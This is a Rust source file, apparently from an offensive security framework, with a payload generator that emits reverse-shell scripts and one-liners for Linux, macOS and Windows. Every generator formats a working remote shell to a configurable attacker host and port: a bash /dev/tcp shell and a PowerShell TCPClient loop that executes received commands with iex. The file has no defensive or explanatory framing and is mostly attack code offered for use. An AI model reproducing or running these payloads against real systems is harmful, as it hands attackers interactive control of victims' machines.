use crate::types::*;
use anyhow::Result;
use serde::{Deserialize, Serialize};

/// Payload configuration
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PayloadConfig {
    pub name: String,
    pub os_type: OsType,
    pub architecture: String,
    pub transport: TransportType,
    pub lhost: String,
    pub lport: u16,
    pub encoded: bool,
    pub obfuscated: bool,
}

/// Payload generator
pub struct PayloadGenerator;

impl PayloadGenerator {
    pub fn new() -> Self {
        Self
    }

    pub fn generate(&self, config: &PayloadConfig) -> Result<Vec<u8>> {
        match config.os_type {
            OsType::Linux => self.generate_linux_payload(config),
            OsType::Windows => self.generate_windows_payload(config),
            OsType::MacOs => self.generate_macos_payload(config),
            _ => Err(anyhow::anyhow!("Unsupported OS type")),
        }
    }

    fn generate_linux_payload(&self, config: &PayloadConfig) -> Result<Vec<u8>> {
        // Generate a basic bash reverse shell
        let script = format!(
            r#"#!/bin/bash
bash -i >& /dev/tcp/{}/{} 0>&1
"#,
            config.lhost, config.lport
        );

        Ok(script.into_bytes())
    }

    fn generate_windows_payload(&self, config: &PayloadConfig) -> Result<Vec<u8>> {
        // Generate a basic PowerShell reverse shell
        let script = format!(
            r#"$client = New-Object System.Net.Sockets.TCPClient('{}',{});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"#,
            config.lhost, config.lport
        );

        Ok(script.into_bytes())
    }

    fn generate_macos_payload(&self, config: &PayloadConfig) -> Result<Vec<u8>> {
        // Generate a basic bash reverse shell (similar to Linux)
        let script = format!(
            r#"#!/bin/bash
bash -i >& /dev/tcp/{}/{} 0>&1
"#,
            config.lhost, config.lport
        );

        Ok(script.into_bytes())
    }

    pub fn generate_oneliner(&self, config: &PayloadConfig) -> Result<String> {
        match config.os_type {
            OsType::Linux | OsType::MacOs => Ok(format!(
                "bash -c 'bash -i >& /dev/tcp/{}/{} 0>&1'",
                config.lhost, config.lport
            )),
            OsType::Windows => Ok(format!(
                "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{}',{});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\"",
                config.lhost, config.lport
            )),
            _ => Err(anyhow::anyhow!("Unsupported OS type")),
        }
    }
}

impl Default for PayloadGenerator {
    fn default() -> Self {
        Self::new()
    }
}
